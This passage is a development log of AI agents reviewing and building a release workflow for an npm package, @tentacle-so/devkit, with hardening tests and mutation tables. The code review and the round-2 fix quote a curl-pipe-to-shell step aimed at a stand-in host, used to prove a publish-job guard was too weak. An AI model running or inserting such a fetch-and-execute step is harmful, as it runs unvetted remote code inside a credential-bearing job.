7. **«A call alone and a group behave the same» is false.** The catch in `runPrepared` covers only the group. The alone path (`executor.ts:363`, `executeCall` awaited) still propagates a rejection, and per the `finishCall` comment that is deliberate. State the asymmetry. Also, «unreachable today» ignores `span` (`agent.ts:2719`), which runs inside `executeCall`. That path hung before, so the catch is no regression, but say so.
8. **The runtime form of the opaque `Reasoning` is not specified.** If it is a symbol brand, a WeakMap handle or a class instance, then `JSON.stringify(result.messages)` drops it silently. That breaks the stateless server use case the README advertises, and a silent drop is a bug (§8). Specify a plain JSON-safe value that is opaque by type only, and add a round-trip test through `JSON.parse(JSON.stringify(…))`. (`source` is `openai:<model>`, `openai.ts:292`, so it is stable across processes.)
9. **One failure-mode row has no code behind it.** The row «`crypto.subtle` missing → `ImageVerifyUnavailableError`» does not match `inline-images.ts:29`, which throws a plain `Error`, and the Files list does not change it. Choose the class and add the file.
10. **Zod.** `zod/v4/core` `toJSONSchema` takes `$ZodType` only. A zod 3.25 user with classic `import { z } from "zod"` schemas fails, so the `^3.25` peer is honest only with `zod/v4` imports. Put that in the README, and add a loud `DevkitUsageError` for a v3 schema (no `_zod`). «The v3 adapter stays in `./internal`» has no home: `internal.ts` (the old barrel) does not export `zod.ts`, and `kernel/test/tool.test.ts:7-10` uses v3 + `zodToJsonSchema`. Say where it lives, or delete it together with the workspace `zod-to-json-schema` peer, and say how that test changes.
11. *Nit:* the files that import the root are 7, not 8 (6 core + `agent.ts:86`). The deep paths are 14, not 15.
12. *Nit:* the planned `LoopHooks` doc line cites the `agent-task-lane` golden. Notes/debt says that ungated golden was replaced by the gated one (`8604b7492`) in S2a round 3, so cite the current one.
13. *Nit:* the emitted `.d.ts` keep `./x.ts` specifiers (measured: `rewriteRelativeImportExtensions` rewrites JS only). TS 5.7 consumers resolve them on node16 AND bundler (measured, `skipLibCheck: false`, rc 0), but older TS may not. Pin the minimum TS in the consumer CI and the README.
14. *Nit:* `devkit.yml` should set `permissions: contents: read`. Step 7 (`npm view … dist.attestations` right after the publish) can race registry propagation; give it a bounded retry.

**Attacks tried:** (1) a `.d.ts` closure emit of the error re-exports → leak (f1). (2) A consumer typecheck of `.ts`-specifier `.d.ts` on node16/bundler → OK (f13). (3) A push-access attacker against the release (tag on a branch, edited workflow, poisoned dev dependency) → f2/f3. (4) The workflow's permissions vs its steps → f4. (5) The runtimes and settings tentacle passes vs the hardening → no behaviour change. (6) JSON persistence of `result.messages` → f8. (7) zod v3 schemas through v4 core → f10.

## Plan review — S3 round 2

*— claude-opus-5-5, 2026-12-27. Fresh context, but the SAME model as the planner, so shared blind spots are possible. The S3a code review should use a different model.*

**VERDICT: APPROVE.** All 14 findings of «Plan review — S3» are closed by «S3 plan revision 1». The nits below are for the executor and do not block.

**Each finding, checked against the code at `edbbbe056`:**

- **1 closed.** The error classes carry only leaf types: `CutToolCallInfo` (`stream-cut.ts:6`) and `ConnectionPhase` (`retry.ts:42`). `ImageVerifyUnavailableError` has no fields. The closure check is now an allowlist, and my repro is its red-first case.
- **2 and 4 closed** by the three jobs (`build`, `publish`, `release`). `publish` has no checkout, no install and no scripts, and `release` has its own `contents: write`.
- **3 closed** by the tag ruleset (owner step 0), plus the ancestor-of-`main` check and the build summary. The residual risk is stated honestly.
- **5 and 14 closed** by an exact Node version with its bundled npm, actions pinned by SHA (with a test), `devkit.yml` at `contents: read`, and a bounded retry on the attestation check.
- **6 closed, and my finding was half wrong.** The quotes on `--allow-publish`, «at least one of these flags is required», «`npm stage publish` is always allowed», «independent», «up to 10» vs «one configuration», and npm ≥ 11.15.0 are all confirmed on the live pages (re-read today). The web form does have an «Allowed actions» field, so the rebuttal holds. Environment enforcement correctly stays UNVERIFIED.
- **7 closed.** The asymmetry between a call alone and a group is stated, and `span` (`agent.ts:2719`) is named and covered by a test.
- **8 closed.** `ReasoningRecord` holds only strings (`model.ts:65-83`), and the provider ids are stable (`openai.ts:292`, `anthropic.ts:164`). The brand exists only in the types. Images come out as base64 strings. There is a test that sends the messages through JSON.
- **9 closed** (`inline-images.ts:29` is changed, and a test covers it).
- **10 closed, and measured.** On zod 3.25.76, a schema from `zod` has no `_zod` and one from `zod/v4` does. `toJSONSchema` on a v3 schema throws `TypeError: … schema._zod.def`. So the `_zod` check is the right discriminator, and refusing v3 loudly is needed.
- **11 and 12 fixed in place.**
- **13 closed** (the minimum TypeScript is pinned and tested).

**Nits (for the executor, none blocking):**
1. `ModelConnectionError` calls `connectionFailureSummary` (`retry.ts:65`). That function has to move into `errors.ts` too. The STOP rule mentions only types.
2. For an annotated tag, `gh api repos/<a>/git/ref/tags/<t>` returns the sha of the tag OBJECT, not the commit. The executor must dereference it (`git/tags/<sha>` → `object.sha`). Otherwise `uses:` fails, loudly at least.
3. The closure allowlist covers local files. `zod.d.ts` will also import the bare specifier `zod/v4/core`. Name it as the ONLY allowed external specifier.
4. R2 residual: the `sha256` proves the tarball was not changed between `build` and `publish`. It does not prove `build` was honest: a poisoned dependency in `build` could change the bytes before they are hashed. Use `bun install --frozen-lockfile --ignore-scripts` in `build` and write this residual down next to R3's.
5. `tool.test.ts` line numbers: `z` is imported at `:7` and `zodToJsonSchema` at `:8` (R10 says `:8`/`:9`).
6. FYI, measured: Zod 4's `toJSONSchema` emits `$schema` (draft 2020-12) and `additionalProperties: false`, unlike today's v3 output. The planned snapshot pins it. Check that the providers' `toDraft2020` path accepts it.

**Attacks tried this round:**
- The leaf move against the real constructors → nit 1.
- Zod v3 vs v4 at runtime → R10 holds.
- The npm quotes against the live docs → R6 holds, and my own finding was corrected.
- How SHA pinning resolves annotated tags → nit 2.
- Whether the bytes are honest across the job split → nit 4.

## Execution — S3

*— claude-opus-5-5, 2026-12-27*

S3a and S3b executed as planned in «Implementation — S3» + «S3 plan revision 1»
(+ the round-2 nits). Two commits on this branch: S3a (`078fe6691`), then S3b.
**Nothing was published**: no `npm publish`, no `npm login`, no token read;
the release workflow was written and tested as a file, never run.

**Owner questions (both reversible before the first publish) — taken as
recommended, PROVISIONAL:** Q1 the `0.0.0` placeholder bootstrap
(`bun run devkit:pack --placeholder` builds it: 4 files, 12 195 B); Q2 a GitHub
environment `npm` with the owner as required reviewer (`devkit-release.yml`
`publish.environment: npm`). Changing either is a one-file edit.

### As built — S3a (kernel)

- **Load-bearing assumption re-proved first:** `grep '@tentacle/kernel'
  packages/*/package.json apps/*/package.json` → only `workspace:*` (agent,
  core, providers).
- **Entry split:** `git mv src/index.ts src/internal.ts` (barrel unchanged but
  the header and the removed `run.ts` line); new façade
  `packages/kernel/src/index.ts`; `package.json:10` `./internal`;
  `tsconfig.json:16` the `@tentacle/kernel/internal` path; the 7 tentacle
  importers switched specifier only (`core/src/{model,tool,truncation,
  history-validity,image-file,attachments}.ts`, `agent/src/agent.ts:86`).
- **R1 leaf:** `src/errors.ts` holds the six classes + `CutToolCallInfo`,
  `ConnectionPhase` and `connectionFailureSummary` (nit 1), no imports; the old
  homes import + re-export. Identity pinned (`contract.test.ts`, «the façade's
  error classes are the internal ones»).
- **Façade** `src/devkit/`: `types.ts` (structural, import-free),
  `types.test-d.ts` (both-ways `Same<>` vs `ToolCall`/`Usage`/`RetryInfo`/
  `KernelToolContext`; `RetryOptions` = `RetryPolicy` minus `sleep`/`random`),
  `model.ts`, `tool.ts`, `registry.ts` (the two `WeakMap`s), `messages.ts`,
  `images.ts` (replaces `inline-images.ts`; `ImageVerifyUnavailableError`, R9),
  `run.ts` (eager run, `deferred()` not `withResolvers`, `RunQueue`,
  `return()` → `controller.abort()` at `run.ts:142`, `approveAuthorizer`
  `:152`), `stop.ts`, `errors.ts` (`DevkitUsageError`). `src/run.ts` and
  `src/inline-images.ts` deleted.
- **Hardening:** `executor.ts:150` `authorize` required, `authorizeOf` deleted,
  `allowAll` → `authorizeAll` `:206`, `kernelToolRound` passes it explicitly
  `:238`; `runPrepared` catch `:690-696` (group path only, R7); `loop.ts:602`
  the `runTools` throw; `loop.ts:130` the «Not public API» doc line;
  `tool.ts:79` `parseToolInput` inside a `try`.
- **`./zod`** (`src/zod.ts`): `zod/v4/core` `toJSONSchema` + `safeParse`, `_zod`
  check → `DevkitUsageError`; built through `defineTool`. v3 adapter, its
  `zod-to-json-schema` peer/devDependency and the `zodToJsonSchema` test case
  deleted; `bun.lock` −4 lines. Nit 6: the emitted schema passes
  `toDraft2020` unchanged (repro `.tentacle/tmp/tentacle-devkit-s3/draft.ts`).
- **API report:** `scripts/devkit-api.ts` (TS compiler API, in memory) +
  `packages/kernel/test/api-report.test.ts`: export allowlist (11 names),
  closure allowlist (`devkit/{errors,model,run,tool,types}`, `errors`, `index`,
  `zod`), the ONLY external `zod/v4/core` (nit 3), snapshot
  `packages/kernel/api/devkit.api.d.ts` (`bun run devkit:api`). Runs in 0.4 s.

### As built — S3b (build, package, CI, release)

- `packages/kernel/{tsconfig.build.json,publish.json,pack-files.txt,README.md,CHANGELOG.md}`;
  `scripts/devkit-build.ts` (`REPOSITORY_URL` `:26`, asserted against `git
  remote get-url origin`; no-`.ts`-specifier grep over `dist/**/*.js`;
  `--placeholder`), `scripts/devkit-pack.ts` (`npm pack --dry-run --json`, exact
  list, cap `MAX_UNPACKED_BYTES = 422_000` `:19` = 337 699 B measured + 25%);
  root scripts `devkit:api|build|pack`; `.gitignore` `packages/kernel/.publish/`.
- `packages/kernel/consumer/`: `package.json` (zod 4.6.7, miniflare
  4.20260730.0, typescript 5.7.2, @types/node 24.19.5), `scenario.mjs` (the
  journey, runtime-neutral, reads `test/fixtures/journey.json`), `journey.mjs`
  (Node/Bun + the `ERR_PACKAGE_PATH_NOT_EXPORTED` deep-import check on Node),
  `worker.mjs` + `workerd.mjs` (miniflare), `typecheck.ts` +
  `tsconfig.{node16,bundler}.json` (`skipLibCheck: false`, `lib: ES2023`,
  `types: ["node"]`).
- `.github/workflows/devkit.yml` (`pack` → `consumer` ×5 runtimes, `types`
  ×TS 5.7.2/5.9.3; `contents: read`) and `.github/workflows/devkit-release.yml`
  (`build` → `publish` → `release`, R2/R3/R4). Action SHAs resolved with `gh
  api …/git/ref/tags/<tag>`, all lightweight (`object.type: commit`, nit 2 —
  an annotated one would be dereferenced via `git/tags/<sha>`):
  checkout v7.0.1 `3d3c42e5aac5ba805825da76410c181273ba90b1`, setup-bun v2.2.0
  `0c5077e51419868618aeaa5fe8019c62421857d6`, setup-node v7.2.0
  `8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce`, upload-artifact v7.0.2
  `cf430e030ddbb5b0abf93d22962f4752f3646cd9`, download-artifact v8.0.2
  `9000827ccba6bdab643e8b6fd33ac0654aef8333`. Node pinned **24.24.0**
  (bundled npm 11.21.3 ≥ 11.5.1; nodejs.org dist index); 22.24.0, 20.20.2 for
  the legs.
- `scripts/test/{devkit-manifest,devkit-release-workflow}.test.ts`;
  `changelog.d/tentacle-devkit.added.md`.

### Evidence

**Red first (on the assertion).** Hardening tests on the pre-fix kernel:
`loop.test.ts` (`expect(received).toContain` — the guard «loop kept going»),
`tool.test.ts` (`error: validator bug` rejected), `contract.test.ts` group
cases (`error: db down` / `span broke` unhandled — the hang's companion) and
the `allowAll` grep guard (`+ "executor.ts"`). The façade tests against a
temporary façade over TODAY's `src/run.ts` (then replaced):

```
(fail) runAgent — lifecycle > 1. never iterated: the run still completes and `result` resolves [2001.79ms]
(fail) runAgent — lifecycle > 2. `break` after the first text → cancelled, the fetch saw the abort, no half message [2008.42ms]
(fail) runAgent — lifecycle > 3. a second iteration is a DevkitUsageError [3.74ms]
(fail) runAgent — lifecycle > 4. `usage` events per round, `result.usage` their sum [1.08ms]
(fail) runAgent — approve > 5. approve → false / { deny } / throw …
(fail) runAgent — misuse and runtimes > 7. no ES2024 API (Node 20) > a run on a globalThis without Promise.withResolvers completes [0.14ms]
```

API report on the old barrel (`index.ts` = `export * from "./internal.ts"`):
assertion 1 red (`+ "ANTHROPIC_DEFAULT_MAX_TOKENS"`, `+ "CANCELLED_TOOL_NOTE"`,
…). The reviewer's repro shape (errors re-exported from their homes):
assertion 2 red, `+ "model.d.ts"`, `+ "providers/{images,openai,retry}.d.ts"`,
`+ "stream-cut.d.ts"`, `+ "tool-call-leak.d.ts"`. The report also caught a
real leak during execution: `stopOf` in `devkit/run.ts` pulled `loop.d.ts` →
moved to `devkit/stop.ts`. S3b: `devkit-manifest.test.ts` 6/6 red against a
stub builder returning `{}`; `devkit-release-workflow.test.ts` 9/10 red with
no workflow file.

**Mutations (each applied, shown red, reverted; `git diff` clean after):**

| # | Mutation | Red |
|---|---|---|
| M1 | façade `return()` does not abort | devkit-run case 2 |
| M2 | `runPrepared` rethrows (no catch) | both group cases |
| M3 | `export { runLoop }` from `index.ts` | api-report 1, 2, 3 |
| M4 | delete `authorize:` from `agent.ts` `runRound` | `tsc`: `Property 'authorize' is missing … RoundInput<ChatMessage, …>` |
| M5 | executor's tool message with `content: ""` | journey (b), both APIs |
| M6 | `reasoning` dropped on the way out | round-trip, both APIs |
| M7 | raw `Uint8Array` image out | the parts row + round-trip, both APIs |
| M8 | no `_zod` check | «a classic Zod 3 schema is refused» |
| M9 | no `runTools` → `continue` | the `runTools` loop case |
| M10 | `validate` rethrown | «a throwing validate is an error result» |
| W1 | `NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}` in `publish` | the no-secret/no-token test |
| W2 | `actions/checkout` in `publish` | the publish test |
| W3 | `id-token: write` at workflow level | the three-jobs/permissions test |
| W4 | an action at `@v8` | the SHA-pin test |
| W5 | `Promise.withResolvers` in `devkit/run.ts` | `devkit:build`: `TS2550 … Try changing the 'lib' compiler option to 'es2024'` |

**The compiled package, locally** (the tarball `npm pack` made from
`.publish/`, installed into a copy of `consumer/` under `.tentacle/tmp/`, no
workspace link): `devkit journey OK` on node v20.20.2, v22.24.0, v25.0.0
(`node --test`, `npx node@<v>`), bun 1.4.5 and workerd (miniflare
4.20260730.0); `tsc` node16 + bundler rc 0 on TS 5.7.2, 5.6.3 and 5.9.3;
TS 5.0.4 (R11's one try): no devkit-attributed error — it fails only on
`@types/node` 24 and zod 4's own `.d.ts` (`NoInfer`), so the stated floor
stays 5.7 (the tested one). On node v20.20.2 `typeof Promise.withResolvers`
is `undefined` (the hazard the façade removed).

**`npm pack --dry-run`** (in `packages/kernel/.publish/`, after
`bun run devkit:pack`):

```
📦  @tentacle-so/devkit@0.1.0
Tarball Contents
11.4kB LICENSE
253B NOTICE
8.7kB README.md
169B dist/devkit/errors.d.ts      174B dist/devkit/errors.js
671B dist/devkit/images.d.ts      2.3kB dist/devkit/images.js
1.1kB dist/devkit/messages.d.ts   5.4kB dist/devkit/messages.js
1.3kB dist/devkit/model.d.ts      1.8kB dist/devkit/model.js
863B dist/devkit/registry.d.ts    1.1kB dist/devkit/registry.js
226B dist/devkit/run.d.ts         9.1kB dist/devkit/run.js
275B dist/devkit/stop.d.ts        349B dist/devkit/stop.js
219B dist/devkit/tool.d.ts        1.2kB dist/devkit/tool.js
6.1kB dist/devkit/types.d.ts      411B dist/devkit/types.js
1.1kB dist/dsml.d.ts              2.5kB dist/dsml.js
5.5kB dist/errors.d.ts            6.8kB dist/errors.js
513B dist/event-queue.d.ts        1.8kB dist/event-queue.js
10.0kB dist/executor.d.ts         26.1kB dist/executor.js
1.8kB dist/image-labels.d.ts      2.5kB dist/image-labels.js
1.2kB dist/index.d.ts             904B dist/index.js
11.0kB dist/loop.d.ts             22.1kB dist/loop.js
9.7kB dist/model.d.ts             1.2kB dist/model.js
186B dist/providers/anthropic-cache.d.ts  3.0kB dist/providers/anthropic-cache.js
5.3kB dist/providers/anthropic.d.ts       28.6kB dist/providers/anthropic.js
66B dist/providers/base64.d.ts            1.4kB dist/providers/base64.js
13.3kB dist/providers/images.d.ts         21.6kB dist/providers/images.js
799B dist/providers/json-schema-2020.d.ts 3.3kB dist/providers/json-schema-2020.js
9.7kB dist/providers/openai.d.ts          34.8kB dist/providers/openai.js
4.2kB dist/providers/retry.d.ts           6.3kB dist/providers/retry.js
1.3kB dist/providers/sampling-fields.d.ts 425B dist/providers/sampling-fields.js
2.5kB dist/providers/server-facts.d.ts    3.7kB dist/providers/server-facts.js
719B dist/providers/sse.d.ts              1.4kB dist/providers/sse.js
2.1kB dist/providers/tool-call-stream.d.ts 2.7kB dist/providers/tool-call-stream.js
4.9kB dist/round-plan.d.ts        6.9kB dist/round-plan.js
236B dist/stream-cut.d.ts         315B dist/stream-cut.js
2.3kB dist/tool-call-leak.d.ts    7.4kB dist/tool-call-leak.js
1.7kB dist/tool.d.ts              2.2kB dist/tool.js
1.0kB dist/wire-arguments.d.ts    1.6kB dist/wire-arguments.js
1.2kB dist/zod.d.ts               1.7kB dist/zod.js
1.3kB package.json
Tarball Details
name: @tentacle-so/devkit
version: 0.1.0
filename: tentacle-so-devkit-0.1.0.tgz
package size: 102.2 kB
unpacked size: 337.7 kB
shasum: cc9a332882e044219bea780fa2202ac123621bd8
total files: 72
```

(two columns here for length; npm prints one file per line.) No `src/`, no
`test/`, no `internal.*`, no `.ts` but `.d.ts`; `bun run devkit:pack` → `OK —
72 files, 337699 B unpacked (cap 422000)`.

**Gate:** `bun run check` green at each sub-slice: S3a `30962 pass · 29 skip
· 0 fail` (2179 files), S3b `30977 pass · 29 skip · 0 fail` (2181 files);
typecheck clean; lint `Checked … No fixes applied` (0/0). The diff adds no
skip. Acceptance 1: `git diff --diff-filter=MDR main -- packages/{agent,
providers,core,daemon,cli}/test` = ONE file, `providers/test/web-runtime.test.ts`
(drift 1). The goldens and the single-broker tests ran unchanged and green
in the gate.

### Drift from the plan (and why)

1. **`packages/providers/test/web-runtime.test.ts:23` — its resolver now
   follows `@tentacle/<pkg>/<sub>` through the package's `exports`.** It walked
   only `@tentacle/<pkg>`, so after core moved to `@tentacle/kernel/internal`
   the guard stopped reaching the kernel files and failed (`+ 25 kernel
   files` bundled but not scanned). No assertion changed; the guard is as
   strict as before (it walks the same files again). This breaks the letter
   of acceptance 1 (only ADDED test files) on one helper; the reviewer should
   judge it.
2. **`zodTool` emits the INPUT-side schema** (`toJSONSchema(…, { io: "input"
   })`). The default output side marks a `.default()` field `required` and
   adds `additionalProperties: false`, i.e. tells the model to send fields it
   may omit (measured: `required: ["id","qty"]` vs `["id"]`).
3. **The v3-refusal message** reads «…needs a Zod 4 schema: take z from
   zod/v4 (zod ≥ 3.25) or zod (zod 4)». The planned `import { z } from
   "zod/v4"` text inside the string tripped `web-runtime.test.ts`'s raw
   specifier guard (it matched `from "zod/v4"` in the literal).
4. **`files: ["dist", "NOTICE"]`**, not `["dist"]`: npm auto-includes
   `LICENSE` and `README` but not `NOTICE`, which Apache-2.0 §4(d) asks to ship.
5. **miniflare pinned to 4.20260730.0**, not the latest 5.x: miniflare 5
   replaced the `{ modules, scriptPath, compatibilityDate }` options with a
   new `workers[].config` schema its README does not yet describe; 4.x runs the
   journey on workerd (above).
6. **The release workflow has one `*_TOKEN`: `GH_TOKEN: ${{ github.token }}`**
   in the `release` job (`gh release create` needs it; that job has
   `contents: write` and no `id-token`). The test asserts exactly that — the
   only `_TOKEN` name is `GH_TOKEN`, held only by `release`, equal to
   `${{ github.token }}`; no `secrets.` anywhere — instead of «no `*_TOKEN`».
7. **Two more façade files than listed**, `devkit/registry.ts` and
   `devkit/stop.ts`: the API report's closure allowlist forced them (the
   factories' / `stopOf`'s signatures named `ModelProvider` / `LoopStopReason`).
8. **Small façade decisions not in the plan:** `createOpenAICompatible` sets
   `images: true` (a caller who sends an image means it; the provider default
   is `false`); an `approve` answer that is neither `true`, `false` nor
   `{ deny: string }` throws `DevkitUsageError` (fail-closed and loud);
   `kernelToolRound` takes the authorizer as a 4th parameter (default
   `authorizeAll`) and passes it in the now-required `authorize`.
9. **Biome ignores `packages/kernel/api` and `packages/kernel/.publish`**: the
   generated `.d.ts` snapshot trips `noRedeclare` (one file concatenates the
   closure) and its formatter would rewrite what the test compares.
10. **The consumer journey** is one shared `scenario.mjs` + a checker, run by
    `journey.mjs` (Node via `node --test`, Bun), and by `worker.mjs` inside
    workerd through `workerd.mjs`, so all five legs assert the same list.
11. **The consumer's TypeScript axis** is a separate `types` job (5.7.2,
    5.9.3) on Node 24, not crossed with every runtime leg.

### Unverified (and how to verify)

- **The GitHub CI runs** (`devkit.yml` on a PR, `devkit-release.yml`): not run
  (no push from this task). Verify: open the PR → the `devkit` workflow's 8
  jobs green; record the run URL here. The Node 20 red-first CI proof is stood
  in by devkit-run case 7 (red on the old `run.ts`) and the local
  `node@20.20.2` facts above.
- **That npm enforces the environment name** (R6): undocumented; GitHub's
  environment rule + the tag ruleset are the real gate.
- **The S3a harness bench vs `main`** (behaviour-preservation rule 3; the S3a
  diff touches `loop.ts`/`executor.ts`): the orchestrator's, not run here.
- **Live use (AGENTS §10):** S3 publishes nothing; its live check is the
  consumer CI on the real tarball (pending the PR run). The published-package
  journey is S4's.

### First publish — the owner's exact steps (never an agent's)

0. **GitHub → Settings → Rules → Rulesets → New tag ruleset**: target
   `devkit-v*`; restrict creations, updates and deletions; bypass list: the
   repository owner only. **Settings → Environments → New environment `npm`**:
   required reviewers = the owner; deployment branches and tags = tag pattern
   `devkit-v*`.
1. **Bootstrap the name (Q1, provisional: placeholder).** On the merged
   `main`: `bun install --frozen-lockfile && bun run devkit:pack --placeholder`,
   then `cd packages/kernel/.publish && npm login && npm publish --access
   public` (interactive, 2FA OTP; no token is created). This publishes
   `@tentacle-so/devkit@0.0.0`, README-only.
2. **Configure the trusted publisher — only when the `devkit-v0.1.0` tag is
   ready** (an unused configuration expires after 2 days). On npmjs.com:
   `@tentacle-so/devkit` → **Settings → Trusted publishing → GitHub Actions**:
   organization or user = the repository's GitHub owner; repository =
   `tentacle`; workflow filename = `devkit-release.yml`; environment = `npm`;
   allowed action: publish (the form's exact label is UNVERIFIED). CLI
   equivalent (npm ≥ 11.15.0, 2FA on the account): `npm trust github
   @tentacle-so/devkit --file devkit-release.yml --repo <owner>/tentacle --env
   npm --allow-publish`.
3. **Release 0.1.0.** `packages/kernel/publish.json` is already `0.1.0` and
   `packages/kernel/CHANGELOG.md` has `## [0.1.0]`. After the merge: `git tag
   devkit-v0.1.0 <merged main commit> && git push origin devkit-v0.1.0`. In
   Actions → `devkit-release` → the `build` job's **summary** (commit, tarball
   sha256 + file list, diffs of the package, of `devkit-release.yml` and of the
   API report): read it, then **approve** the `npm` environment for `publish`.
   `release` then checks the provenance attestation (6 tries, 10 s) and creates
   the GitHub release.
4. **After the first green CI publish**: `npm deprecate
   @tentacle-so/devkit@0.0.0 "placeholder"`; then on npmjs.com **Settings →
   Publishing access → "Require two-factor authentication and disallow
   tokens"**.

Not done in S3 (carried, unchanged from the plan): `fix/kernel-group-pins`,
the final-report capabilities pin, the `ECONNREFUSED` flake task; «Not yet»
items in the README. S4 not started.

## Review — S3

*— claude-opus-5-5, 2026-12-27 — fresh context, SAME model as the executor (shared blind spots possible; S3a is load-bearing, so a different-model pass is still advisable).*

**VERDICT: REQUEST-CHANGES** (one finding, small; everything else holds).

**Gate (re-run):** `bun run check` → `30977 pass · 29 skip · 0 fail`, 2181 files, typecheck clean, lint 0/0 — matches Execution.

**Findings**

1. **The publish-job guard does not prove its property** (`scripts/test/devkit-release-workflow.test.ts:91-94`). It claims «only the sha check and npm publish», but each `run:` is matched by `/sha256sum -c|npm publish|npm --version|node --version/` as a SUBSTRING. Mutation: a step `curl -s https://example.invalid/x.sh | sh; npm --version` added to `publish` (the only job holding `id-token: write`) → the suite stays **9 pass / 0 fail**. Nor is the sha check asserted to come BEFORE `npm publish`. Fix: match each `publish` step's `run` exactly against the three committed commands (whole-string allowlist), and assert the order `download-artifact → sha256sum -c → npm publish`. The workflow file itself is correct today; the test is what must hold it.
2. *(nit)* `RunQueue.fail` (`packages/kernel/src/devkit/run.ts`, `fail()`) rejects a pending reader AND keeps `failure`, so the next `next()` throws the same error again (repro `.tentacle/tmp/devkit-s3-review/q/q.ts`: `0 rejected TypeError: boom`, `1 rejected TypeError: boom`); the comment says «thrown once». Clear `failure` when a failer consumed it.
3. *(nit)* `devkit.yml` path filter omits the root `package.json` (the `devkit:*` scripts), `LICENSE`/`NOTICE` (shipped) and `tsconfig.json`; a change there does not run the consumer CI.
4. *(nit)* The shipped `dist/*.js` keep tentacle's internal comments (139 `docs/feat|fix` references, test-file citations). No secret or personal data (grep below), just noise; `removeComments` for `.js` (keeping `.d.ts` JSDoc) is an option.
5. *(nit)* An `approve` that never settles after a `break` keeps `result` pending (the abort does not reach a pending `approve`); worth one README line.

**What holds (verified, not taken from Execution)**

- **Plan match:** S3a/S3b as in «Implementation — S3» + revision 1; drifts 1–11 are justified. Drift 1 (`providers/test/web-runtime.test.ts`) only widens the resolver (now also follows `@tentacle/<pkg>/<sub>`), no assertion changed — accepted.
- **Public `.d.ts`:** `api/devkit.api.d.ts` = `index`, `zod`, `errors`, `devkit/{errors,model,run,tool,types}`; the only external import `zod/v4/core`; no `loop`/`executor`/provider/`RoundInput`/`LoopHooks` type. Exports map: `.`, `./zod`, `./package.json`.
- **Tentacle unchanged:** `git diff 1916a3e05..HEAD` touches no test under `agent|core|daemon|cli|tui` (single-broker test untouched), no golden; only the 7 importers' specifier. **The loop moved** (`loop.ts` `runTools` throw, `executor.ts` required `authorize` + `runPrepared` catch): no added await on tentacle's path, but per the behaviour-preservation rule **the harness bench vs `main` is REQUIRED before merge** (still open in Execution).
- **S3 debt closed:** `runTools` absent → throws; `authorize` required (`authorizeOf` gone); `allowAll` → `authorizeAll` + grep guard; `runPrepared` catch (group path, R7); `validate` in `try`; `withResolvers` gone (W5 compile guard); eager run + `return()` abort; `usage` forwarded; `stopOf` maps `max_token_budget` (test). Carried items as listed.
- **Pack:** rebuilt here; `devkit:pack OK — 72 files, 337699 B`, shasum `cc9a3328…` = Execution's (reproducible). No `src/`, `test/`, `internal.*`, non-`.d.ts` `.ts`; grep for keys / private IPs / home paths in `dist` + README: only public URLs (api.anthropic.com, the already-public GitHub repo).
- **Release workflow:** `permissions: {}`; `id-token` only in `publish` (no checkout/install, sha-checked tarball, `--ignore-scripts`); `contents: write` only in `release`; tag-only trigger, main-ancestry check, `persist-credentials: false`, all actions SHA-pinned, no `secrets.`. Residuals as stated (environment enforcement UNVERIFIED; tag ruleset = owner step 0).
- **Journey actually runs** (installed TARBALL, copy of `consumer/` in `.tentacle/tmp/devkit-s3-review/`): `devkit journey OK` on node v20.20.2, v25.0.0, bun 1.4.5, workerd (miniflare); `tsc` node16 + bundler rc 0. GitHub CI runs still unrun (no push), as Execution says.

**Mutations (each red, reverted; `git status` clean after)**

| # | Mutation | Result |
|---|---|---|
| X1 | `approve` answer truthy instead of `=== true` | devkit-run case 5 `{ deny }` red |
| X2 | `result.messages` keeps the `system` option message | round-trip red, both APIs |
| X3 | a public type referencing `../model.ts` | api-report 2 (`+ model.d.ts`) + 3 red |
| X4 | `workflow_dispatch` added to the release trigger | trigger test red |
| X5 | sha check removed from `publish` | publish test red |
| X6 | `dependencies` in the manifest | manifest test red |
| X7 | installed dist: `tool_result` events dropped | consumer journey FAILED (c), both APIs |
| X8 | installed manifest: `"./dist/*"` exported | consumer journey FAILED (deep import resolved) |
| X9 | arbitrary `curl … \| sh; npm --version` step in `publish` | **green — finding 1** |

**Attacks tried:** a hidden command in the OIDC job (found 1); error re-delivery from the run queue (nit 2); leaking an internal type through the façade (caught); a deep import into `dist/` (caught by the consumer); tarball contents/secret grep (clean); goldens/broker drift (none).

**Executor behaviour:** faithful to the plan, drifts declared with reasons, honest about what was not run (CI, bench, live). One test weaker than its title claims.

## Execution — S3 round 2

*— claude-opus-5-5, 2026-12-27 — answers «## Review — S3» (REQUEST-CHANGES). All five findings fixed; none rebutted. Nothing published.*

| # | Fix | Red first → green |
|---|---|---|
| 1 | `scripts/test/devkit-release-workflow.test.ts` (publish test, `:99`): the `publish` job's steps must EQUAL, in order, `setup-node → the verbatim version assert (`PUBLISH_VERSION_ASSERT`) → download-artifact → `echo "$SHA256  $TARBALL" \| sha256sum -c` → `npm publish "./$TARBALL" --access public --ignore-scripts``; every step `env` value is `${{ needs.build.outputs.(sha256\|tarball) }}`. | The reviewer's X9 (`curl -s https://example.invalid/x.sh \| sh; npm --version` step in `publish`) on the OLD test: `9 pass · 0 fail` (reproduced). On the new test: `(fail) … its steps are EXACTLY …`, `8 pass · 1 fail`. Order mutation (publish before the sha check): same test red. Workflow file unchanged. |
| 2 | `packages/kernel/src/devkit/run.ts:247` — `RunQueue.fail` keeps `failure` only when no reader was waiting, so the error reaches the reader once. | New `devkit-run.test.ts` case «a reader waiting when the run fails gets the error once, then done»: red on the old queue (the 2nd `next()` rejected again with `ModelRequestError … status 400`), green after. |
| 3 | `.github/workflows/devkit.yml` path filters (push + pull_request) add `package.json`, `tsconfig.json`, `LICENSE`, `NOTICE`. | New test «its path filter covers everything that shapes the package» (exact sorted list): red before the edit (`9 pass · 1 fail`), green after. |
| 4 | `scripts/devkit-build.ts:141` — two tsc passes: JS with `--removeComments --declaration false`, then `--emitDeclarationOnly` (the `.d.ts` keep their JSDoc for editors). The build now FAILS on any `docs/(feat\|fix\|eval)/` left in a shipped `.js`. | That check on the old one-pass build: `error: …/dist/image-labels.js: an internal docs/ reference survived the build`; after: 0 `.js` files with such a reference (24 `.d.ts` keep JSDoc, by choice). |
| 5 | `packages/kernel/README.md` (Tools): `approve` gets no signal; one that never settles keeps the run and `run.result` waiting after a cancel or `break` — give it its own timeout. | Docs only. |

